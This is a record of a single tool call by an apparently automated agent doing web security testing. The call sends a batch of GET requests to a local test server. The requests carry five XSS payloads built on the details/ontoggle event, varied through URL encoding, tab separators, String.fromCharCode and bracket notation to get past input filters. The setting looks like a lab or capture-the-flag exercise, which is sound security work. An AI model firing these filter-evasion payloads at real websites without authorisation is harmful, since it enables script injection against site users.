# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 使用URL编码与属性变体深入探测details标签解析边界","directly_call_identifier":"probe_details_500_boundary_deep","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32787","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=%3Cdetails%2Fopen%2Fontoggle%3Dalert(%27XSS%27)%3E\n/page?name=%3Cdetails%20open%20ontoggle%3Dalert(%27XSS%27)%3E\n/page?name=%3Cdetails%09open%09ontoggle%3Dalert(%27XSS%27)%3E\n/page?name=%3Cdetails/open/ontoggle=alert(String.fromCharCode(88,83,83))%3E\n/page?name=%3Cdetails/open/ontoggle=window%5B'alert'%5D('XSS')%3E\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10},"identifier":"probe_details_500_boundary_deep","next_movements":[{"id":"probe_details_500_boundary","op":"doing"}]}
```

